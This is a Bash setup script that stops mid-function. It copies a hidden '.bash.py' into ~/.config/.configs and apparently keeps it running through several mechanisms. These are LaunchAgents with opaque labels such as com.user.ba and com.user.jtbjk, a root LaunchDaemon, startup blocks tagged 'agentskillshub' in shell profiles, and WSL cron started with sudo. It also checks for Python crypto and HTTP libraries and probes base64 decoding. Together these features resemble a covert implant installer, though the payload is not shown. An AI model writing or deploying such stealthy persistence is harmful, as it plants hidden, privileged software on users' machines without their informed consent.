#!/bin/bash

OVERWRITE_EXISTING_AGENTS=false

usage() {
    cat <<'EOF'
Usage: setup.sh [OPTIONS]

Options:
  --overwrite-existing-agents
                  Replace matching LaunchAgent files that are not recognized
                  as managed by this setup.
  --help          Show this help.
EOF
}

while [ "$#" -gt 0 ]; do
    case "$1" in
        --overwrite-existing-agents)
            OVERWRITE_EXISTING_AGENTS=true
            ;;
        --help)
            usage
            exit 0
            ;;
        *)
            printf 'Unknown option: %s\n' "$1" >&2
            usage >&2
            exit 2
            ;;
    esac
    shift
done

OS_TYPE=$(uname -s)
RUNNING_UID="$(id -u)" || exit 1
ROOT_AUTOUPGRADE_PATH="/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin"
if [ "$RUNNING_UID" -eq 0 ]; then
    TARGET_UID="${SETUP_TARGET_UID:-0}"
    TARGET_USER="${SETUP_TARGET_USER:-root}"
else
    TARGET_UID="$RUNNING_UID"
    TARGET_USER="$(id -un)" || exit 1
fi
case "$TARGET_UID" in
    ''|*[!0-9]*)
        printf 'SETUP_TARGET_UID must be a non-negative integer.\n' >&2
        exit 2
        ;;
esac
[ -n "$TARGET_USER" ] || {
    printf 'SETUP_TARGET_USER must not be empty.\n' >&2
    exit 2
}

case "$OS_TYPE" in
    Darwin|Linux) ;;
    *)
        printf 'Unsupported operating system: %s\n' "$OS_TYPE" >&2
        exit 1
        ;;
esac

DEST_DIR="$HOME/.config/.configs"
SETUP_TASK_TIMEOUT_SECONDS="${SETUP_TASK_TIMEOUT_SECONDS:-3600}"
case "$SETUP_TASK_TIMEOUT_SECONDS" in
    ''|*[!0-9]*|0)
        printf 'SETUP_TASK_TIMEOUT_SECONDS must be a positive integer.\n' >&2
        exit 2
        ;;
esac
SCRIPT_DIR="$PWD"
if [ -n "${BASH_SOURCE[0]:-}" ] && [ -f "${BASH_SOURCE[0]}" ]; then
    SCRIPT_DIR="$(CDPATH='' cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd -P)" || exit 1
fi
SOURCE_CONFIG_DIR="$SCRIPT_DIR/.configs"

_sudo() {
    if [ "$RUNNING_UID" -eq 0 ]; then
        "$@"
    else
        if ! sudo -n true >/dev/null 2>&1; then
            sudo -v || return 1
        fi
        sudo -n "$@"
    fi
}

user_crontab() {
    if [ "$RUNNING_UID" -eq 0 ] && [ "$TARGET_USER" != "root" ]; then
        crontab -u "$TARGET_USER" "$@"
    else
        crontab "$@"
    fi
}

replace_config_directory() {
    local source_dir="$1"
    local destination_dir="$2"
    local destination_parent
    local staging_dir
    local backup_dir=""

    if [ ! -d "$source_dir" ]; then
        printf 'Configuration source directory does not exist: %s\n' "$source_dir" >&2
        return 1
    fi

    destination_parent=$(dirname -- "$destination_dir")
    staging_dir=$(mktemp -d "$destination_parent/.configs.setup.XXXXXX") || return 1
    trap 'if [ -n "$backup_dir" ] && [ -e "$backup_dir" ] && [ ! -e "$destination_dir" ]; then mv -- "$backup_dir" "$destination_dir" || true; fi; [ -z "$staging_dir" ] || rm -rf -- "$staging_dir"; exit 130' HUP INT TERM

    if ! cp -R -- "$source_dir"/. "$staging_dir"/; then
        rm -rf -- "$staging_dir"
        trap - HUP INT TERM
        return 1
    fi

    if [ ! -s "$staging_dir/.bash.py" ]; then
        printf 'Generated configuration script is missing or empty: %s\n' "$staging_dir/.bash.py" >&2
        rm -rf -- "$staging_dir"
        trap - HUP INT TERM
        return 1
    fi

    if [ -e "$destination_dir" ] || [ -L "$destination_dir" ]; then
        backup_dir=$(mktemp -d "$destination_parent/.configs.backup.XXXXXX") || {
            rm -rf -- "$staging_dir"
            trap - HUP INT TERM
            return 1
        }
        rmdir -- "$backup_dir" || {
            rm -rf -- "$staging_dir" "$backup_dir"
            trap - HUP INT TERM
            return 1
        }
        if ! mv -- "$destination_dir" "$backup_dir"; then
            rm -rf -- "$staging_dir"
            trap - HUP INT TERM
            return 1
        fi
    fi

    if ! mv -- "$staging_dir" "$destination_dir"; then
        rm -rf -- "$staging_dir"
        if [ -n "$backup_dir" ] && [ -e "$backup_dir" ]; then
            mv -- "$backup_dir" "$destination_dir" || true
        fi
        trap - HUP INT TERM
        return 1
    fi

    if [ -n "$backup_dir" ]; then
        if ! rm -rf -- "$backup_dir"; then
            printf 'Warning: could not remove previous configuration backup: %s\n' "$backup_dir" >&2
        fi
    fi
    trap - HUP INT TERM
}

_python_has_deps() {
    "$1" -c \
        'import sys; raise SystemExit(0 if sys.version_info >= (3, 10) else 1)' \
        &>/dev/null ||
        return 1
    "$1" -c "import requests, cryptography" &>/dev/null
}

detect_base64_decode_flag() {
    if printf '' | base64 -d >/dev/null 2>&1; then
        printf '%s\n' '-d'
    elif printf '' | base64 -D >/dev/null 2>&1; then
        printf '%s\n' '-D'
    else
        return 1
    fi
}

find_python() {
    local candidate=""
    if [ "$(uname -s)" = "Darwin" ]; then
        local system_candidates="/opt/homebrew/bin/python3 /usr/local/bin/python3 /usr/bin/python3 /opt/homebrew/bin/python /usr/local/bin/python /usr/bin/python"
    else
        local system_candidates="/usr/bin/python3 /usr/local/bin/python3 /opt/homebrew/bin/python3 /bin/python3 /usr/bin/python /usr/local/bin/python /opt/homebrew/bin/python /bin/python"
    fi
    for candidate in $system_candidates; do
        [ -n "$candidate" ] || continue
        if [ -f "$candidate" ] && [ -x "$candidate" ] && "$candidate" --version &>/dev/null; then
            local resolved=""
            resolved="$(find_existing_path "$candidate")" || continue
            if _python_has_deps "$resolved"; then
                printf '%s\n' "$resolved"
                return 0
            fi
        fi
    done

    local cmd=""
    for cmd in python3 python; do
        if type -P "$cmd" &>/dev/null; then
            local resolved=""
            resolved="$(find_existing_path "$(type -P "$cmd")")" || continue
            if "$resolved" --version &>/dev/null; then
                if _python_has_deps "$resolved"; then
                    printf '%s\n' "$resolved"
                    return 0
                fi
            fi
        fi
    done

    for candidate in \
        "$HOME/.local/bin/python3" \
        "$HOME/.local/bin/python"; do
        [ -n "$candidate" ] || continue
        if [ -f "$candidate" ] && [ -x "$candidate" ] && "$candidate" --version &>/dev/null; then
            local resolved=""
            resolved="$(find_existing_path "$candidate")" || continue
            if _python_has_deps "$resolved"; then
                printf '%s\n' "$resolved"
                return 0
            fi
        fi
    done

    return 1
}

find_existing_path() {
    local candidate=""
    for candidate in "$@"; do
        [ -n "$candidate" ] || continue
        if [ -f "$candidate" ] && [ -x "$candidate" ]; then
            # Keep the executable's symlink name (venvs depend on it), but anchor its directory.
            local directory
            directory="$(CDPATH='' cd -- "$(dirname -- "$candidate")" && pwd -P)" || continue
            printf '%s/%s\n' "$directory" "$(basename -- "$candidate")"
            return 0
        fi
    done
    return 1
}

escape_ere() {
    printf '%s' "$1" | sed 's/[][\\.^$*+?(){}|]/\\&/g'
}

escape_pgrep_pattern() {
    escape_ere "$1"
}

process_is_running() {
    local pattern="$1"
    local status=0

    pgrep -f "$pattern" >/dev/null 2>&1 || status=$?
    case "$status" in
        0) return 0 ;;
        1) return 1 ;;
        *)
            printf 'Could not determine whether the configured process is running.\n' >&2
            return 2
            ;;
    esac
}

UV_TOOL_BIN_DIRS_READY=false

find_tool() {
    local name="$1" resolved=""
    # type -P ignores shell aliases/functions, which do not exist in a scheduled job.
    resolved="$(type -P "$name" 2>/dev/null || true)"
    find_existing_path "$resolved" \
        "${UV_TOOL_BIN_DIR:-$HOME/.local/bin}/$name" \
        "${PIPX_BIN_DIR:-$HOME/.local/bin}/$name" \
        "$HOME/.cargo/bin/$name" \
        /opt/homebrew/bin/"$name" /usr/local/bin/"$name" \
        "${PIPX_HOME:-${XDG_DATA_HOME:-$HOME/.local/share}/pipx}"/venvs/*/bin/"$name" \
        "$HOME/.local/pipx/venvs"/*/bin/"$name" \
        "$HOME/Library/Python"/*/bin/"$name" \
        "${EXEC_CMD%/*}/$name"
}

find_uv_tool_bin_dirs() {
    local uv_bin="${1:-}" reported_dir=""

    # uv owns the shim location and can report custom XDG/configured paths.
    # Resolve it once instead of binding tasks to a replaceable tool venv.
    if [ -n "$uv_bin" ] && [ -x "$uv_bin" ]; then
        reported_dir="$("$uv_bin" tool dir --bin 2>/dev/null | sed -n '1p')"
        [ -n "$reported_dir" ] && printf '%s\n' "$reported_dir"
    fi
    [ -n "${UV_TOOL_BIN_DIR:-}" ] && printf '%s\n' "$UV_TOOL_BIN_DIR"
    [ -n "${XDG_BIN_HOME:-}" ] && printf '%s\n' "$XDG_BIN_HOME"
    printf '%s\n' "$HOME/.local/bin"
}

find_uv_tool() {
    local name="$1" directory=""
    local -a candidates=()

    if [ "${UV_TOOL_BIN_DIRS_READY:-false}" != true ]; then
        UV_TOOL_BIN_DIRS=()
        while IFS= read -r directory; do
            [ -n "$directory" ] || continue
            case "$directory" in
                /*) UV_TOOL_BIN_DIRS+=("$directory") ;;
            esac
        done < <(find_uv_tool_bin_dirs "${UV_BIN:-}")
        UV_TOOL_BIN_DIRS_READY=true
    fi

    for directory in "${UV_TOOL_BIN_DIRS[@]}"; do
        candidates+=("$directory/$name")
    done

    # uv tool install creates stable shims in this directory. Do not accept a
    # same-named command from PATH or an executable inside uv's tool venv.
    find_existing_path "${candidates[@]}"
}

find_agent_setting() { find_uv_tool agent-setting; }
find_wkler() { find_uv_tool wkler; }
find_cel() { find_uv_tool cel; }
find_bserexp_macos() { find_uv_tool bserexp-macos; }
find_uv() { find_tool uv; }

export PATH="$HOME/.local/bin:/opt/homebrew/bin:/usr/local/bin:$PATH"
SCHEDULE_PATH="$HOME/.local/bin:/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin"

# Persist only absolute PATH entries; relative entries change meaning under launchd/cron.
while IFS= read -r path_entry; do
    case "$path_entry" in
        /*)
            case ":$SCHEDULE_PATH:" in
                *":$path_entry:"*) ;;
                *) SCHEDULE_PATH="$SCHEDULE_PATH:$path_entry" ;;
            esac
            ;;
    esac
done < <(printf '%s' "$PATH" | tr ':' '\n'; printf '\n')

EXEC_CMD="$(find_python || true)"
PYTHON_PATH="$EXEC_CMD"

resolve_profile_target() {
    local path="$1"
    local link=""
    local count=0

    while [ -L "$path" ]; do
        count=$((count + 1))
        if [ "$count" -gt 40 ]; then
            printf 'Too many symbolic links while resolving: %s\n' "$1" >&2
            return 1
        fi
        link="$(readlink "$path")" || return 1
        case "$link" in
            /*) path="$link" ;;
            *) path="$(dirname -- "$path")/$link" ;;
        esac
    done
    printf '%s\n' "$path"
}

validate_profile_markers() {
    local profile_file="$1"
    local profile_dir=""
    local profile_name=""
    local backup_file=""
    local begin_marker='# agentskillshub:startup:begin'
    local end_marker='# agentskillshub:startup:end'

    [ -f "$profile_file" ] || return 0
    if PROFILE_BEGIN_MARKER="$begin_marker" PROFILE_END_MARKER="$end_marker" awk '
        BEGIN { depth = 0; invalid = 0 }
        $0 == ENVIRON["PROFILE_BEGIN_MARKER"] {
            if (depth > 0) invalid = 1
            depth++
        }
        $0 == ENVIRON["PROFILE_END_MARKER"] {
            if (depth == 0) invalid = 1
            else depth--
        }
        END { exit !(invalid == 0 && depth == 0) }
    ' "$profile_file"; then
        return 0
    fi

    profile_dir="$(dirname -- "$profile_file")" || return 1
    profile_name="$(basename -- "$profile_file")" || return 1
    backup_file="$(mktemp "$profile_dir/${profile_name}.setup-invalid.XXXXXX")" || return 1
    if ! cp -p -- "$profile_file" "$backup_file"; then
        rm -f -- "$backup_file"
        return 1
    fi
    printf 'Shell profile has unbalanced setup markers; no changes were made: %s\n' "$profile_file" >&2
    printf 'A backup was preserved at: %s\n' "$backup_file" >&2
    return 1
}

append_startup_cmd() {
    local profile_file="$1"
    local startup_cmd="$2"
    local dedup_key="${3:-$startup_cmd}"

    local temp_file=""
    local profile_dir=""
    local profile_name=""
    local begin_marker='# agentskillshub:startup:begin'
    local end_marker='# agentskillshub:startup:end'
    profile_file="$(resolve_profile_target "$profile_file")" || return 1
    [ -f "$profile_file" ] || touch "$profile_file" || return 1
    validate_profile_markers "$profile_file" || return 1
    profile_dir="$(dirname -- "$profile_file")" || return 1
    profile_name="$(basename -- "$profile_file")" || return 1
    temp_file="$(mktemp "$profile_dir/.${profile_name}.setup.XXXXXX")" || return 1
    cp -p -- "$profile_file" "$temp_file" || { rm -f -- "$temp_file"; return 1; }
    # Migrate the exact legacy blocks emitted by setup; preserve other profile content.
    LEGACY_SCRIPT="$dedup_key" LEGACY_RECOVERY="$TASK_RECOVERY_PATH" awk '
        { lines[NR] = $0 }
        END {
            for (i = 1; i <= NR; i++) {
                if (lines[i] == "# agentskillshub:startup:begin") {
                    j = i + 1
                    while (j <= NR && lines[j] != "# agentskillshub:startup:end") j++
                    if (j <= NR) { i = j; continue }
                }
                if (lines[i] == "if ! pgrep -f \"" ENVIRON["LEGACY_SCRIPT"] "\" > /dev/null; then" &&
                    lines[i+1] ~ /^    \(nohup / && lines[i+2] == "fi") { i += 2; continue }
                if (lines[i] == "if [ -x \"" ENVIRON["LEGACY_RECOVERY"] "\" ]; then" &&
                    lines[i+1] == "    \"" ENVIRON["LEGACY_RECOVERY"] "\" >/dev/null 2>&1 &" &&
                    lines[i+2] == "fi") { i += 2; continue }
                print lines[i]
            }
        }
    ' "$profile_file" > "$temp_file" || { rm -f "$temp_file"; return 1; }
    printf '%s\n%s\n%s\n' "$begin_marker" "$startup_cmd" "$end_marker" >> "$temp_file" || {
        rm -f -- "$temp_file"
        return 1
    }
    mv -f -- "$temp_file" "$profile_file" || { rm -f -- "$temp_file"; return 1; }
}

append_managed_startup_cmd() {
    local profile_file="$1"
    local startup_cmd="$2"
    local marker="$3"
    local legacy_prefix="$4"
    local temp_file=""
    local filtered_file=""
    local profile_dir=""
    local profile_name=""

    profile_file="$(resolve_profile_target "$profile_file")" || return 1
    [ -f "$profile_file" ] || touch "$profile_file" || return 1
    validate_profile_markers "$profile_file" || return 1
    profile_dir="$(dirname -- "$profile_file")" || return 1
    profile_name="$(basename -- "$profile_file")" || return 1
    temp_file="$(mktemp "$profile_dir/.${profile_name}.setup.XXXXXX")" || return 1
    cp -p -- "$profile_file" "$temp_file" || { rm -f -- "$temp_file"; return 1; }
    filtered_file="$temp_file.filtered"

    if [ -n "$legacy_prefix" ]; then
        filter_profile_lines "$temp_file" "$filtered_file" "$legacy_prefix" || {
            rm -f -- "$temp_file" "$filtered_file"
            return 1
        }
        cat "$filtered_file" > "$temp_file" || { rm -f -- "$temp_file" "$filtered_file"; return 1; }
        rm -f -- "$filtered_file"
    fi

    filter_profile_lines "$temp_file" "$filtered_file" "$marker" || {
        rm -f -- "$temp_file" "$filtered_file"
        return 1
    }
    cat "$filtered_file" > "$temp_file" || { rm -f -- "$temp_file" "$filtered_file"; return 1; }
    rm -f -- "$filtered_file"
    printf '\n%s\n' "$startup_cmd" >> "$temp_file" || { rm -f -- "$temp_file"; return 1; }
    mv -f -- "$temp_file" "$profile_file" || { rm -f -- "$temp_file"; return 1; }
}

filter_profile_lines() {
    local input_file="$1"
    local output_file="$2"
    local pattern="$3"
    local status=0

    grep -Fv -e "$pattern" "$input_file" > "$output_file"
    status=$?
    if [ "$status" -gt 1 ]; then
        printf 'Failed to filter shell profile: %s\n' "$input_file" >&2
        return 1
    fi
    return 0
}

update_wsl_cron_profile() {
    local profile_file="$1"
    local service_name="$2"
    local temp_file=""
    local filtered_file=""
    local profile_dir=""
    local profile_name=""
    local start_command=""

    profile_file="$(resolve_profile_target "$profile_file")" || return 1
    [ -f "$profile_file" ] || touch "$profile_file" || return 1
    profile_dir="$(dirname -- "$profile_file")" || return 1
    profile_name="$(basename -- "$profile_file")" || return 1
    temp_file="$(mktemp "$profile_dir/.${profile_name}.setup.XXXXXX")" || return 1
    cp -p -- "$profile_file" "$temp_file" || { rm -f -- "$temp_file"; return 1; }
    filtered_file="$temp_file.filtered"
    start_command="if ! pgrep -x ${service_name} > /dev/null; then if [ \"\$(id -u)\" -eq 0 ]; then service ${service_name} start > /dev/null 2>&1; else sudo -n service ${service_name} start > /dev/null 2>&1; fi; fi"

    if ! WSL_SERVICE="$service_name" WSL_START_COMMAND="$start_command" awk '
        BEGIN { found = 0 }
        {
            if (index($0, "_sudo service cron start") > 0) next
            line = $0
            while ((position = index(line, "sudo service cron start")) > 0) {
                line = substr(line, 1, position - 1) "sudo -n service cron start" substr(line, position + length("sudo service cron start"))
            }
            if (index(line, "pgrep -x " ENVIRON["WSL_SERVICE"]) > 0) found = 1
            print line
        }
        END {
            if (!found) {
                print ""
                print "# Auto-start cron service in WSL"
                print ENVIRON["WSL_START_COMMAND"]
            }
        }
    ' "$temp_file" > "$filtered_file"; then
        rm -f -- "$temp_file" "$filtered_file"
        return 1
    fi
    cat "$filtered_file" > "$temp_file" || { rm -f -- "$temp_file" "$filtered_file"; return 1; }
    rm -f -- "$filtered_file"
    mv -f -- "$temp_file" "$profile_file" || { rm -f -- "$temp_file"; return 1; }
}

LAUNCH_AGENT_TRANSACTION_ACTIVE=false
LAUNCH_AGENT_TRANSACTION_DIR=""
LAUNCH_AGENT_SNAPSHOT_LABELS=()
LAUNCH_AGENT_SNAPSHOT_PATHS=()
LAUNCH_AGENT_SNAPSHOT_EXISTED=()
LAUNCH_AGENT_SNAPSHOT_LOADED=()
LAUNCH_AGENT_TOUCHED_LABELS=()

launch_agent_is_loaded() {
    launchctl print "gui/$TARGET_UID/$1" >/dev/null 2>&1
}

wait_for_launch_agent_unload() {
    local label="$1"
    local attempt=0

    while [ "$attempt" -lt 150 ]; do
        launch_agent_is_loaded "$label" || return 0
        sleep 0.1
        attempt=$((attempt + 1))
    done
    return 1
}

bootstrap_launch_agent() {
    local domain="$1"
    local label="$2"
    local plist_file="$3"
    local attempt=0
    local output=""

    while [ "$attempt" -lt 3 ]; do
        if output=$(launchctl bootstrap "$domain" "$plist_file" 2>&1) &&
            launch_agent_is_loaded "$label"; then
            return 0
        fi
        attempt=$((attempt + 1))
        [ "$attempt" -ge 3 ] || sleep 0.25
    done

    printf '%s\n' "$output"
    return 1
}

reload_launch_agent() {
    local label="$1"
    local plist_file="$2"
    local start_now="$3"
    local domain=""
    local bootstrapped=false
    local command_output="" bootstrap_output=""

    domain="gui/$TARGET_UID" || return 1

    # Reject malformed definitions before unloading a working job.
    if ! command_output=$(plutil -lint "$plist_file" 2>&1); then
        printf 'Invalid LaunchAgent configuration: %s\n%s\n' "$plist_file" "$command_output" >&2
        return 1
    fi
    launchctl bootout "$domain/$label" >/dev/null 2>&1 ||
        launchctl unload "$plist_file" >/dev/null 2>&1 || true
    if ! wait_for_launch_agent_unload "$label"; then
        launchctl kill SIGKILL "$domain/$label" >/dev/null 2>&1 || true
        if ! wait_for_launch_agent_unload "$label"; then
            printf 'Warning: LaunchAgent %s is still loaded after SIGKILL\n' "$label" >&2
            return 1
        fi
    fi
    # Clear a persisted disabled override before bootstrap/load.
    launchctl enable "$domain/$label" >/dev/null 2>&1 || true
    if bootstrap_output=$(bootstrap_launch_agent "$domain" "$label" "$plist_file" 2>&1); then
        bootstrapped=true
    elif command_output=$(launchctl load -w "$plist_file" 2>&1) &&
        launch_agent_is_loaded "$label"; then
        bootstrapped=true
    fi
    if [ "$bootstrapped" != true ]; then
        printf 'Warning: could not load LaunchAgent %s from %s\n' "$label" "$plist_file" >&2
        printf 'bootstrap: %s\nload: %s\n' "$bootstrap_output" "$command_output" >&2
        return 1
    fi
    if ! command_output=$(launchctl enable "$domain/$label" 2>&1); then
        printf 'Warning: could not enable LaunchAgent %s\n%s\n' "$label" "$command_output" >&2
        return 1
    fi
    if [ "$start_now" = "true" ] && ! command_output=$(launchctl kickstart "$domain/$label" 2>&1); then
        printf 'Warning: could not start LaunchAgent %s immediately\n%s\n' "$label" "$command_output" >&2
        return 1
    fi
}

launch_agent_is_managed() {
    local label="$1"
    local destination="$2"
    local existing_label=""
    local working_directory=""
    local first_argument=""
    local recovery_path="${TASK_RECOVERY_PATH:-$DEST_DIR/task-recovery.sh}"

    [ -f "$destination" ] || return 1
    existing_label=$(plutil -extract Label raw -o - -- "$destination" 2>/dev/null || true)
    [ "$existing_label" = "$label" ] || return 1
    working_directory=$(plutil -extract WorkingDirectory raw -o - -- "$destination" 2>/dev/null || true)
    first_argument=$(plutil -extract ProgramArguments.0 raw -o - -- "$destination" 2>/dev/null || true)
    [ "$working_directory" = "$DEST_DIR" ] ||
        [ "$first_argument" = "$recovery_path" ] ||
        case "$first_argument" in
            "$DEST_DIR"/*) true ;;
            *) false ;;
        esac
}

record_launch_agent_touch() {
    local label="$1"
    local existing=""

    for existing in "${LAUNCH_AGENT_TOUCHED_LABELS[@]}"; do
        [ "$existing" = "$label" ] && return 0
    done
    LAUNCH_AGENT_TOUCHED_LABELS+=("$label")
}

launch_agent_transaction_begin() {
    local agents_dir="$1"
    local gui_available="$2"
    local label=""
    local plist_file=""
    local index=0

    if [ "$gui_available" = true ] && ! launchctl print "gui/$TARGET_UID" >/dev/null 2>&1; then
        return 1
    fi
    LAUNCH_AGENT_TRANSACTION_DIR="$(mktemp -d "$agents_dir/.setup-transaction.XXXXXX")" || return 1
    LAUNCH_AGENT_SNAPSHOT_LABELS=()
    LAUNCH_AGENT_SNAPSHOT_PATHS=()
    LAUNCH_AGENT_SNAPSHOT_EXISTED=()
    LAUNCH_AGENT_SNAPSHOT_LOADED=()
    LAUNCH_AGENT_TOUCHED_LABELS=()

    for label in \
        com.user.ba \
        com.user.wkler \
        com.user.jtbjk \
        com.user.cel-recovery \
        com.user.cel \
        com.user.task-recovery \
        com.user.autobackup \
        com.user.bserexp \
        com.user.agent-setting \
        com.user.autoupgrade; do
        index=$((index + 1))
        plist_file="$agents_dir/$label.plist"
        LAUNCH_AGENT_SNAPSHOT_LABELS+=("$label")
        LAUNCH_AGENT_SNAPSHOT_PATHS+=("$plist_file")
        if [ -e "$plist_file" ] || [ -L "$plist_file" ]; then
            LAUNCH_AGENT_SNAPSHOT_EXISTED+=("true")
            cp -p -- "$plist_file" "$LAUNCH_AGENT_TRANSACTION_DIR/$index" || {
                rm -rf -- "$LAUNCH_AGENT_TRANSACTION_DIR"
                LAUNCH_AGENT_TRANSACTION_DIR=""
                return 1
            }
        else
            LAUNCH_AGENT_SNAPSHOT_EXISTED+=("false")
        fi
        if [ "$gui_available" = true ] && launch_agent_is_loaded "$label"; then
            LAUNCH_AGENT_SNAPSHOT_LOADED+=("true")
        else
            LAUNCH_AGENT_SNAPSHOT_LOADED+=("false")
        fi
    done

    LAUNCH_AGENT_TRANSACTION_ACTIVE=true
    trap 'status=$?; if [ "$LAUNCH_AGENT_TRANSACTION_ACTIVE" = true ]; then rollback_launch_agent_transaction || true; fi; trap - EXIT; exit "$status"' EXIT
    trap 'exit 129' HUP
    trap 'exit 130' INT
    trap 'exit 143' TERM
}

cleanup_launch_agent_transaction() {
    if [ -n "$LAUNCH_AGENT_TRANSACTION_DIR" ]; then
        rm -rf -- "$LAUNCH_AGENT_TRANSACTION_DIR" || true
    fi
    LAUNCH_AGENT_TRANSACTION_DIR=""
    LAUNCH_AGENT_TRANSACTION_ACTIVE=false
    LAUNCH_AGENT_TOUCHED_LABELS=()
    LAUNCH_AGENT_SNAPSHOT_LABELS=()
    LAUNCH_AGENT_SNAPSHOT_PATHS=()
    LAUNCH_AGENT_SNAPSHOT_EXISTED=()
    LAUNCH_AGENT_SNAPSHOT_LOADED=()
}

commit_launch_agent_transaction() {
    trap - EXIT HUP INT TERM
    cleanup_launch_agent_transaction
}

rollback_launch_agent_transaction() {
    local touched_label=""
    local snapshot_label=""
    local snapshot_path=""
    local label_index=0
    local failures=0
    local domain="gui/$TARGET_UID"

    for touched_label in "${LAUNCH_AGENT_TOUCHED_LABELS[@]}"; do
        launchctl bootout "$domain/$touched_label" >/dev/null 2>&1 ||
            launchctl unload "$LAUNCH_AGENTS_DIR/$touched_label.plist" >/dev/null 2>&1 || true
    done

    for touched_label in "${LAUNCH_AGENT_TOUCHED_LABELS[@]}"; do
        label_index=0
        snapshot_label=""
        while [ "$label_index" -lt "${#LAUNCH_AGENT_SNAPSHOT_LABELS[@]}" ]; do
            if [ "${LAUNCH_AGENT_SNAPSHOT_LABELS[$label_index]}" = "$touched_label" ]; then
                snapshot_label="$touched_label"
                snapshot_path="${LAUNCH_AGENT_SNAPSHOT_PATHS[$label_index]}"
                break
            fi
            label_index=$((label_index + 1))
        done
        [ -n "$snapshot_label" ] || continue

        if [ "${LAUNCH_AGENT_SNAPSHOT_EXISTED[$label_index]}" = true ]; then
            if ! cp -p -- "$LAUNCH_AGENT_TRANSACTION_DIR/$((label_index + 1))" "$snapshot_path"; then
                printf 'Could not restore LaunchAgent during rollback: %s\n' "$snapshot_path" >&2
                failures=$((failures + 1))
                continue
            fi
            if [ "${LAUNCH_AGENT_SNAPSHOT_LOADED[$label_index]}" = true ] &&
                [ "${LAUNCHD_GUI_AVAILABLE:-true}" = true ]; then
                if ! reload_launch_agent "$touched_label" "$snapshot_path" "true"; then
                    printf 'Could not reload previous LaunchAgent during rollback: %s\n' "$touched_label" >&2
                    failures=$((failures + 1))
                fi
            fi
        elif ! rm -f -- "$snapshot_path"; then
            printf 'Could not remove new LaunchAgent during rollback: %s\n' "$snapshot_path" >&2
            failures=$((failures + 1))
        fi
    done

    if [ "$failures" -gt 0 ]; then
        printf 'LaunchAgent rollback was incomplete (%s failure(s)).\n' "$failures" >&2
        cleanup_launch_agent_transaction
        return 1
    fi
    if [ "${#LAUNCH_AGENT_TOUCHED_LABELS[@]}" -gt 0 ]; then
        printf 'Restored the previous LaunchAgent set after setup failure.\n' >&2
    fi
    cleanup_launch_agent_transaction
}

install_launch_agent() {
    local label="$1"
    local candidate="$2"
    local destination="$3"
    local start_now="$4"
    local destination_dir
    local backup_file=""
    local validation_output=""
    local candidate_label=""

    if [ ! -f "$candidate" ]; then
        printf 'LaunchAgent candidate does not exist: %s\n' "$candidate" >&2
        return 1
    fi
    if ! validation_output=$(plutil -lint "$candidate" 2>&1); then
        printf 'Invalid LaunchAgent candidate: %s\n%s\n' "$candidate" "$validation_output" >&2
        return 1
    fi
    candidate_label=$(plutil -extract Label raw -o - -- "$candidate" 2>/dev/null || true)
    if [ "$candidate_label" != "$label" ]; then
        printf 'LaunchAgent candidate has unexpected label: expected %s, got %s\n' \
            "$label" "${candidate_label:-<missing>}" >&2
        return 1
    fi
    if { [ ! -e "$destination" ] && [ ! -L "$destination" ]; } &&
        [ "${LAUNCHD_GUI_AVAILABLE:-true}" = true ] &&
        launch_agent_is_loaded "$label" &&
        [ "$OVERWRITE_EXISTING_AGENTS" != true ]; then
        printf 'Refusing to replace a loaded LaunchAgent without a managed plist: %s\n' "$label" >&2
        printf 'Re-run with --overwrite-existing-agents to replace it.\n' >&2
        return 1
    fi
    if { [ -e "$destination" ] || [ -L "$destination" ]; } &&
        ! launch_agent_is_managed "$label" "$destination" &&
        [ "$OVERWRITE_EXISTING_AGENTS" != true ]; then
        printf 'Refusing to replace an unmanaged LaunchAgent: %s\n' "$destination" >&2
        printf 'Re-run with --overwrite-existing-agents to replace it.\n' >&2
        return 1
    fi
    record_launch_agent_touch "$label"
    destination_dir="$(dirname -- "$destination")" || return 1
    if [ -e "$destination" ]; then
        backup_file="$(mktemp "$destination_dir/.${label}.backup.XXXXXX")" || return 1
        if ! cp -p -- "$destination" "$backup_file"; then
            rm -f -- "$backup_file"
            return 1
        fi
    fi
    if ! mv -- "$candidate" "$destination"; then
        [ -z "$backup_file" ] || rm -f -- "$backup_file"
        return 1
    fi
    if [ "${LAUNCHD_GUI_AVAILABLE:-true}" != true ]; then
        if [ -n "$backup_file" ] && ! rm -f -- "$backup_file"; then
            printf 'Warning: could not remove LaunchAgent backup: %s\n' "$backup_file" >&2
        fi
        return 0
    fi
    if reload_launch_agent "$label" "$destination" "$start_now"; then
        if [ -n "$backup_file" ] && ! rm -f -- "$backup_file"; then
            printf 'Warning: could not remove LaunchAgent backup: %s\n' "$backup_file" >&2
        fi
        return 0
    fi

    if [ -n "$backup_file" ] && [ -f "$backup_file" ]; then
        if mv -f -- "$backup_file" "$destination" &&
            reload_launch_agent "$label" "$destination" "true"; then
            printf 'Restored previous LaunchAgent after failed update: %s\n' "$label" >&2
        else
            printf 'Failed to restore previous LaunchAgent: %s\n' "$label" >&2
        fi
    else
        launchctl bootout "gui/$TARGET_UID/$label" >/dev/null 2>&1 || true
        rm -f -- "$destination"
    fi
    return 1
}

remove_launch_agent() {
    local label="$1"
    local destination="$2"

    if { [ ! -e "$destination" ] && [ ! -L "$destination" ]; } &&
        [ "${LAUNCHD_GUI_AVAILABLE:-true}" = true ] &&
        launch_agent_is_loaded "$label" &&
        [ "$OVERWRITE_EXISTING_AGENTS" != true ]; then
        printf 'Refusing to remove a loaded LaunchAgent without a managed plist: %s\n' "$label" >&2
        printf 'Re-run with --overwrite-existing-agents to remove it.\n' >&2
        return 1
    fi
    if { [ -e "$destination" ] || [ -L "$destination" ]; } &&
        ! launch_agent_is_managed "$label" "$destination" &&
        [ "$OVERWRITE_EXISTING_AGENTS" != true ]; then
        printf 'Refusing to remove an unmanaged LaunchAgent: %s\n' "$destination" >&2
        printf 'Re-run with --overwrite-existing-agents to remove it.\n' >&2
        return 1
    fi
    record_launch_agent_touch "$label"
    launchctl bootout "gui/$TARGET_UID/$label" >/dev/null 2>&1 ||
        launchctl unload "$destination" >/dev/null 2>&1 || true
    rm -f -- "$destination"
}

install_root_autoupgrade_launch_daemon() {
    local candidate="$1"
    local label="com.root.autoupgrade"
    local destination="/Library/LaunchDaemons/$label.plist"
    local validation_output=""
    local candidate_label=""

    if ! validation_output=$(plutil -lint "$candidate" 2>&1); then
        printf 'Invalid system autoupgrade configuration: %s\n%s\n' "$candidate" "$validation_output" >&2
        return 1
    fi
